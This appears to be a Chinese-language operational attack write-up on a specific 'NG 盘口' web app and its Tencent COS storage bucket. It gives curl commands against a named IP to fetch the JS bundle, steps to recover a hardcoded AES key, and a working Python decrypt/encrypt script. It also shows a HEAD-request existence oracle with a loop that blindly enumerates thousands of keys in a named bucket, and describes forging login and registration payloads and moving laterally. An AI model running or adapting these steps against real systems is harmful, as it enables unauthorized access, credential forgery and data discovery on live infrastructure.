# NG 盘口 SPA：硬编码 AES 密钥还原 + 欠费 COS 桶 HEAD 存在性预言机

> 配套条目：id=491 `ng-pankou-sbin-01a02-hardcoded-aes-register-captcha-bypass-p`
> 同一密钥用于加密注册/登录报文的 username/password，伪造凭据的完整脚本见 491。本条只讲提取、解密与桶测活。

## 一、前置

1. SPA 可达（本环境为 IP:端口直连 + 自签证书，curl 必须 `-k`）。
2. Python3 + pycryptodome。
3. 桶测活侧：只要知道桶名 + region 即可，**不需要**任何凭据。

## 二、取 bundle

```bash
curl -sk https://38.190.211.170:32011/ -o index.html
# 从 index.html 取引用的入口 JS（本例 /h5_static/js/index-DYaPosX3.js）
curl -sk https://38.190.211.170:32011/h5_static/js/index-DYaPosX3.js -o bundle.js
grep -oE 'APP_PWD:"[^"]+"|CryptoJS\.enc\.Hex\.parse\("[0-9a-fA-F]+"\)' bundle.js
```

命中形态：

```
APP_PWD:"RmgzKzIxPTlfOEJnZEs5NA=="
iv=window.CryptoJS.enc.Hex.parse("0000000000000000")
```

## 三、还原密钥

APP_PWD 是 **base64(反转后的 key)**：

```bash
python3 - <<'EOF'
import base64
raw = base64.b64decode('RmgzKzIxPTlfOEJnZEs5NA==').decode()
print(raw, '->', raw[::-1])   # Fh3+21=9_8BgdK94 -> 49KdgB8_9=12+3hF
EOF
```

算法口径（bundle 内加密函数原文形态 `AES.encrypt(e, SHA256(bn), CBC+Pkcs7)`）：

- key = `SHA256(APP_PWD)` 32 字节
- `AES-256-CBC`，`IV = 16 × 0x00`，PKCS7，密文 base64

密钥写死、服务端从不换钥也不发挑战 → 一次提取可长期复用。

## 四、解密密文字段

页面里以 base64 形式下发的字段（本例 `VITE_XIANLU_LIST`）：

```python
#!/usr/bin/env python3
import base64, hashlib, sys
from Crypto.Cipher import AES
from Crypto.Util.Padding import unpad

APP_PWD = "49KdgB8_9=12+3hF"
KEY = hashlib.sha256(APP_PWD.encode()).digest()
IV = b"\x00" * 16

def dec(b64):
    return unpad(AES.new(KEY, AES.MODE_CBC, IV).decrypt(base64.b64decode(b64)), 16).decode("utf-8", "replace")

def enc(s):
    from Crypto.Util.Padding import pad
    return base64.b64encode(AES.new(KEY, AES.MODE_CBC, IV).encrypt(pad(s.encode(), 16))).decode()

if __name__ == "__main__":
    if sys.argv[1] == "dec":
        print(dec(sys.argv[2]))
    else:
        print(enc(sys.argv[2]))
```

实测输出为 14 条线路配置 URL 明文（`https://wsngrk.mcglzx.com/public/ng_online.txt`、`https://ngws.it1991.com/storage/ng_online.txt` 等）。
这些 URL 又可作为下一轮 SPA/桶的入口继续横向。

## 五、欠费桶的 HEAD 存在性预言机

账户欠费时该 COS 桶的数据面全封：

| 请求 | 回显 |
|---|---|
| `GET https://ng-rk-1321363570.cos.ap-hongkong.myqcloud.com/?list-type=2` | 403（匿名列举被拒） |
| `GET .../storage/ng_online.txt` | 451 `Due to your account is arrears` |
| `HEAD .../storage/ng_online.txt` | **200**，`Content-Length: 1218`、`ETag: "5a2a2f75b2bb9001e1eefd43eeb05a3e"`、`Last-Modified: Thu, 29 May 2025 07:00:48 GMT` |
| `HEAD .../definitely-not-exist-abc123.txt` | 404 |

**HEAD 不受欠费影响**，因此是欠费期唯一信道，可当完整存在性预言机。

```bash
# 单点判据：必须成对做
curl -sI -o /dev/null -w '%{http_code}\n' https://ng-rk-1321363570.cos.ap-hongkong.myqcloud.com/storage/ng_online.txt   # 200
curl -sI -o /dev/null -w '%{http_code}\n' https://ng-rk-1321363570.cos.ap-hongkong.myqcloud.com/no-such-key-xyz.txt            # 404

# 批量盲枚举（5720 条常见键：storage/、public/、backup/、db、sql、config、*.zip…）
while read -r k; do
  c=$(curl -sI -o /dev/null -w '%{http_code}' --max-time 8 \
      "https://ng-rk-1321363570.cos.ap-hongkong.myqcloud.com/$k")
  [ "$c" = "200" ] && echo "HIT $k"
done < keys.txt
```

本次 5720 键结果：5615×404、1×200（`storage/ng_online.txt`）→ 桶内只有单一线路配置对象，无备份/SQL/配置，不必再投入枚举。

## 六、判据与失败原因

- 解密成功：明文为合法 URL 列表；乱码 → 检查 IV 是否全零、是否误用 AES-128、key 是否忘记 SHA256、是否漏了 base64。
- 反转忘了做：解出乱码或 padding error，这是最常见的坑。
- 桶 HEAD 全 403：桶可能开了「公有读私有写 + 需签名」，或域名形状不对（COS 支持 `cos.<region>.myqcloud.com` 与加速域名，别用自定义 CDN 域当桶域）。
- 桶 HEAD 200 但对象 GET 200：说明没欠费，直接匿名下载即可，不必走预言机。

## 七、证伪条件

- APP_PWD 换钥或 IV 非全零 → 密钥结论失效，重抠 bundle。
- 欠费充值后 GET 恢复 200 → 「数据面完全封闭、HEAD 是唯一信道」不再成立，但 HEAD 预言机本身仍可用。
- 若桶改为私有 + 关闭匿名 HEAD → 预言机整体失效。

## 八、影响

1. 可离线解密线路配置、伪造任意 username/password 加密报文（配合 491 可直接注册/登录）。
2. 欠费/封禁期仍能用 HEAD 摸清桶内文件清单与大小、修改时间，为充值后取数或换站复用做准备。